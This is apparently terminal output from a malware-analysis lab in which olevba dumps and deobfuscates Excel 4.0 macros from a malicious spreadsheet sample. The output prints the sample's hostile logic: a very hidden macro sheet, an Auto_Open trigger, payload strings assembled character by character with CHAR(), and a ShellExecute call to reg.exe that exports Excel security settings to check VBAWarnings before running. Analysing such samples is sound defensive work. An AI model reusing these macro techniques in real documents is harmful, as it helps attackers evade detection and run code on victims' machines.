                 0006     28 FORMULA : Cell Formula - R70C8 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R71C6 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R71C7 len=6 ptgInt 69 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R71C8 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R72C6 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R72C7 len=6 ptgInt 120 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R72C8 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R73C6 len=6 ptgInt 51 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R73C7 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R73C8 len=6 ptgInt 100 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R74C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R74C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R74C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R75C6 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R75C7 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R75C8 len=13 ptgInt 108 ptgFuncV CHAR (0x006f) ptgInt 51 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R76C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R76C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R76C8 len=6 ptgInt 50 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R77C6 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R77C7 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R77C8 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R78C6 len=6 ptgInt 58 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R78C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R78C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R79C6 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R79C7 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R79C8 len=6 ptgInt 120 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R80C6 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R80C7 len=6 ptgInt 97 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R80C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R81C6 len=13 ptgInt 115 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R81C7 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R81C8 len=13 ptgInt 34 ptgFuncV CHAR (0x006f) ptgInt 44 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R82C6 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R82C7 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R82C8 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R83C6 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R83C7 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R83C8 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R84C6 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R84C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R84C8 len=6 ptgInt 58 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R85C6 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R85C7 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R85C8 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R86C6 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R86C7 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R86C8 len=6 ptgInt 85 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R87C6 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R87C7 len=6 ptgInt 39 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R87C8 len=13 ptgInt 115 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R88C6 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R88C7 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R88C8 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R89C6 len=13 ptgInt 105 ptgFuncV CHAR (0x006f) ptgInt 99 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R89C7 len=6 ptgInt 32 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R89C8 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R90C6 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R90C7 len=6 ptgInt 99 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R90C8 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R91C6 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R91C7 len=6 ptgInt 111 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R91C8 len=6 ptgInt 80 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R92C6 len=6 ptgInt 109 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R92C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R92C8 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R93C6 len=6 ptgInt 106 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R93C7 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R93C8 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R94C6 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R94C7 len=6 ptgInt 117 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R94C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R95C6 len=13 ptgInt 53 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R95C7 len=6 ptgInt 112 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R95C8 len=13 ptgInt 105 ptgFuncV CHAR (0x006f) ptgInt 99 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R96C6 len=6 ptgInt 102 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R96C7 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R96C8 len=6 ptgInt 92 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R97C6 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R97C7 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R97C8 len=6 ptgInt 98 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R98C6 len=6 ptgInt 104 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R98C7 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R98C8 len=6 ptgInt 109 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R99C6 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R99C7 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R99C8 len=6 ptgInt 106 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R100C6 len=6 ptgInt 109 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R100C7 len=6 ptgInt 50 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R100C8 len=6 ptgInt 110 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R101C6 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R101C7 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R101C8 len=13 ptgInt 53 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R102C6 len=6 ptgInt 34 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R102C8 len=6 ptgInt 102 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R103C6 len=13 ptgInt 44 ptgFuncV CHAR (0x006f) ptgInt 48 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R103C8 len=6 ptgInt 46 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R104C6 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R104C8 len=6 ptgInt 104 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R105C6 len=6 ptgInt 48 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R105C8 len=6 ptgInt 116 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R106C6 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R106C8 len=6 ptgInt 109 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R107C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R108C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R109C8 len=13 ptgInt 68 ptgFuncV CHAR (0x006f) ptgInt 108 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R110C8 len=6 ptgInt 108 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R111C8 len=6 ptgInt 82 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R112C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R113C8 len=6 ptgInt 103 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R114C8 len=6 ptgInt 105 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R115C8 len=6 ptgInt 115 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R116C8 len=13 ptgInt 116 ptgFuncV CHAR (0x006f) ptgInt 101 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R117C8 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R118C8 len=6 ptgInt 83 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R119C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R120C8 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R121C8 len=6 ptgInt 118 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R122C8 len=6 ptgInt 101 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R123C8 len=6 ptgInt 114 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     35 FORMULA : Cell Formula - R124C8 len=13 ptgInt 34 ptgFuncV CHAR (0x006f) ptgInt 44 ptgFuncV CHAR (0x006f) ptgConcat 
                 0207      5 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R125C8 len=6 ptgInt 48 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R126C8 len=6 ptgInt 44 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R127C8 len=6 ptgInt 53 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R128C8 len=6 ptgInt 41 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 '0006    200 FORMULA : Cell Formula - R727C10 len=178 ptgStr "Shell32" ptgStr "ShellExecuteA" ptgStr "JJCCCJJ" ptgInt 0 ptgStr "open" ptgStr "C:\\Windows\\system32\\reg.exe" ptgStr "EXPORT HKCU\\Software\\Microsoft\\Office\\" ptgInt 2 ptgFuncV GET.WORKSPACE (0x00ba) ptgConcat ptgStr "\\Excel\\Security c:\\users\\public\\1.reg /y" ptgConcat ptgInt 0 ptgInt 5 ptgFuncVarV args 9 func CALL (0x0096) '
                 0006     45 FORMULA : Cell Formula - R728C10 len=23 ptgAttr ptgFuncV NOW (0x004a) ptgStr "00:00:03" ptgAdd ptgFuncVarV args 1 func WAIT (0x8095) 
                 '0006     50 FORMULA : Cell Formula - R729C10 len=28 ptgStr "c:\\users\\public\\1.reg" ptgFuncVarV args 1 func FOPEN (0x0084) '
                 0006     38 FORMULA : Cell Formula - R730C10 len=16 ptgRefV R729C10 ptgAttr ptgInt 215 ptgFuncVarV args 2 func FPOS (0x008b) 
                 0006     37 FORMULA : Cell Formula - R731C10 len=15 ptgRefV R729C10 ptgAttr ptgInt 255 ptgFuncV FREAD (0x0088) 
                 '0207    131 STRING : String Value of a Formula - b\'"VBAWarnings"=dword:00000002\''
                 0006     30 FORMULA : Cell Formula - R732C10 len=8 ptgRefV R729C10 ptgFuncV FCLOSE (0x0085) 
                 '0006     50 FORMULA : Cell Formula - R733C10 len=28 ptgStr "c:\\users\\public\\1.reg" ptgFuncVarV args 1 func FILE.DELETE (0x8006) '
                 0006     71 FORMULA : Cell Formula - R734C10 len=49 ptgStr "0001" ptgRefV R731C10 ptgFuncVarV args 2 func SEARCH (0x0052) ptgFuncV ISNUMBER (0x0080) ptgAttr ptgBool FALSE ptgFuncVarV args 1 func CLOSE (0x8010) ptgAttr ptgRef R1C10 ptgFuncV GOTO (0x0035) ptgAttr ptgFuncVarV args 3 func IF (0x0001) 
                                                                                                                                                                                                                                           
┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$ olevba --deobf sample2-b5d469a07709b5ca6fee934b1e5e8e38.bin 
olevba 0.60.1 on Python 3.11.9 - http://decalage.info/python/oletools
===============================================================================
FILE: sample2-b5d469a07709b5ca6fee934b1e5e8e38.bin
Type: OLE
-------------------------------------------------------------------------------
VBA MACRO xlm_macro.txt 
in file: xlm_macro - OLE stream: 'xlm_macro'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
' 0085     14 BOUNDSHEET : Sheet Information - worksheet or dialog sheet, visible - Sheet
' 0085     18 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, very hidden - CSHykdYHv
' 0018     29 LABEL : Cell Value, String Constant - _xlfn.CONCAT hidden len=2 ptgErr  *INCOMPLETE FORMULA PARSING* Remaining, unparsed expression: b'\x1d'
' 0018     23 LABEL : Cell Value, String Constant - built-in-name 1 Auto_Open len=7 ptgRef3d Sheet!J727 
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 00fd     10 LABELSST : Cell Value, String Constant/ SST
' 002a      2 PRINTHEADERS : Print Row/Column Labels
' Sheet,Reference,Formula,Value
' CSHykdYHv,A1,CHAR(61),""
' CSHykdYHv,B1,[],""
' CSHykdYHv,C1,[],""
' CSHykdYHv,D1,[],""
' CSHykdYHv,E1,[],""
' CSHykdYHv,F1,CHAR(61),""
' CSHykdYHv,G1,[],""
' CSHykdYHv,H1,CHAR(61),""
' CSHykdYHv,I1,[],""
' CSHykdYHv,J1,"FORMULA(A1&A2&A4&A5&A6&A7&A8&A9&A11&A12&A13&A14&A15&A16&A17&A18&A19&A21&A22&A23&A24&A25&A26&A28&A29&A30&A31&A32&A33&A34&A35&A36&A37&A38&A39&A40&A41&A42&A43&A44&A45,K2)",""
' CSHykdYHv,A2,CHAR(73),""
' CSHykdYHv,B2,CHAR(73),""
' CSHykdYHv,C2,CHAR(73),""
' CSHykdYHv,D2,CHAR(73),""
' CSHykdYHv,E2,CHAR(73),""
' CSHykdYHv,F2,CHAR(67),""
' CSHykdYHv,G2,CHAR(65),""
' CSHykdYHv,H2,CHAR(67),""
' CSHykdYHv,I2,CHAR(67),""
' CSHykdYHv,J2,"FORMULA(B1&B2&B4&B5&B6&B7&B8&B9&B11&B12&B13&B14&B15&B16&B17&B18&B19&B21&B22&B23&B24&B25&B26&B28&B29&B30&B31&B32&B33&B34&B35&B36&B37&B38&B39&B40&B41&B42&B43&B44&B45,K4)",""
' CSHykdYHv,A3,CHAR(70),""
' CSHykdYHv,B3,CHAR(70),""
' CSHykdYHv,C3,CHAR(70),""
' CSHykdYHv,D3,CHAR(70),""
' CSHykdYHv,E3,CHAR(70),""
' CSHykdYHv,F3,CHAR(70),""
' CSHykdYHv,G3,CHAR(70),""
' CSHykdYHv,H3,CHAR(70),""
' CSHykdYHv,I3,CHAR(70),""
' CSHykdYHv,A4,CHAR(70),""
' CSHykdYHv,B4,CHAR(70),""
' CSHykdYHv,C4,CHAR(70),""
' CSHykdYHv,D4,CHAR(70),""
' CSHykdYHv,E4,CHAR(70),""
' CSHykdYHv,F4,CHAR(65),""
' CSHykdYHv,G4,CHAR(76),""
' CSHykdYHv,H4,CHAR(65),""
' CSHykdYHv,I4,CHAR(76),""
' CSHykdYHv,J4,"FORMULA(C1&C2&C4&C5&C6&C7&C8&C9&C11&C12&C13&C14&C15&C16&C17&C18&C19&C21&C22&C23&C24&C25&C26&C28&C29&C30&C31&C32&C33&C34&C35&C36&C37&C38&C39,K5)",""
' CSHykdYHv,A5,CHAR(40),""
' CSHykdYHv,B5,CHAR(40),""
' CSHykdYHv,C5,CHAR(40),""
' CSHykdYHv,D5,CHAR(40),""
' CSHykdYHv,E5,CHAR(40),""
' CSHykdYHv,F5,CHAR(76),""
' CSHykdYHv,G5,CHAR(69),""
' CSHykdYHv,H5,CHAR(76),""
' CSHykdYHv,I5,CHAR(79),""
' CSHykdYHv,J5,"FORMULA(D1&D2&D4&D5&D6&D7&D8&D9&D11&D12&D13&D14&D15&D16&D17&D18&D19&D21&D22&D23&D24&D25&D26&D28&D29&D30&D31&D32&D33&D34&D35&D36&D37&D38&D39,K6)",""
' CSHykdYHv,A6,CHAR(71),""
' CSHykdYHv,B6,CHAR(71),""
' CSHykdYHv,C6,CHAR(71),""
' CSHykdYHv,D6,CHAR(71),""
' CSHykdYHv,E6,CHAR(73),""
' CSHykdYHv,F6,CHAR(76)&CHAR(40),""
' CSHykdYHv,G6,CHAR(82),""
' CSHykdYHv,H6,CHAR(76),""
' CSHykdYHv,I6,CHAR(83),""
' CSHykdYHv,J6,"FORMULA(E1&E2&E4&E5&E6&E7&E8&E9&E11&E12&E13&E14&E15&E16&E17&E18&E19&E21&E22&E23&E24&E25&E26&E28&E29&E30&E31&E32&E33&E34&E35&E36&E37&E38&E39&E40&E41&E42&E43&E44&E45&E46&E48&E49&E50&E52&E53&E54&E55&E56&E57&E59&E60&E61&E62&E63&E64&E65&E66&E67&E68&E69&E70,K7)",""
' CSHykdYHv,A7,CHAR(69),""
' CSHykdYHv,B7,CHAR(69),""
' CSHykdYHv,C7,CHAR(69),""
' CSHykdYHv,D7,CHAR(69),""
' CSHykdYHv,E7,CHAR(83),""
' CSHykdYHv,F7,CHAR(34),""
' CSHykdYHv,G7,CHAR(84),""
' CSHykdYHv,H7,CHAR(40)&CHAR(34),""
' CSHykdYHv,I7,CHAR(69),""
' CSHykdYHv,J7,"FORMULA(F1&F2&F4&F5&F6&F7&F8&F9&F11&F12&F13&F14&F15&F16&F17&F18&F19&F21&F22&F23&F24&F25&F26&F28&F29&F30&F31&F32&F33&F34&F35&F36&F37&F38&F39&F40&F41&F42&F43&F44&F45&F46&F48&F49&F50&F52&F53&F54&F55&F56&F57&F59&F60&F61&F62&F63&F64&F65&F66&F67&F68&F69&F70&F71&F72&F73&F74&F75&F76&F77&F78&F79&F80&F81&F82&F83&F84&F85&F86&F87&F88&F89&F90&F91&F92&F93&F94&F95&F96&F97&F98&F99&F100&F101&F102&F103&F104&F105&F106&F107&F108&F109&F110&F111&F112&F113&F114&F115&F116&F117&F118&F119&F120&F121&F122&F123,K8)",""
' CSHykdYHv,A8,CHAR(84),""
' CSHykdYHv,B8,CHAR(84),""
' CSHykdYHv,C8,CHAR(84),""
' CSHykdYHv,D8,CHAR(84),""
' CSHykdYHv,E8,CHAR(78),""
' CSHykdYHv,F8,CHAR(117),""
' CSHykdYHv,G8,CHAR(40),""
' CSHykdYHv,H8,CHAR(83),""
' CSHykdYHv,I8,CHAR(40),""
' CSHykdYHv,J8,"FORMULA(G1&G2&G4&G5&G6&G7&G8&G9&G11&G12&G13&G14&G15&G16&G17&G18&G19&G21&G22&G23&G24&G25&G26&G28&G29&G30&G31&G32&G33&G34&G35&G36&G37&G38&G39&G40&G41&G42&G43&G44&G45&G46&G48&G49&G50&G52&G53&G54&G55&G56&G57&G59&G60&G61&G62&G63&G64&G65&G66&G67&G68&G69&G70&G71&G72&G73&G74&G75&G76&G77&G78&G79&G80&G81&G82&G83&G84&G85&G86&G87&G88&G89&G90&G91&G92&G93&G94&G95&G96&G97&G98&G99&G100&G101,K9)",""
' CSHykdYHv,A9,CHAR(46),""
' CSHykdYHv,B9,CHAR(46),""
' CSHykdYHv,C9,CHAR(46),""
' CSHykdYHv,D9,CHAR(46),""
' CSHykdYHv,E9,CHAR(85),""
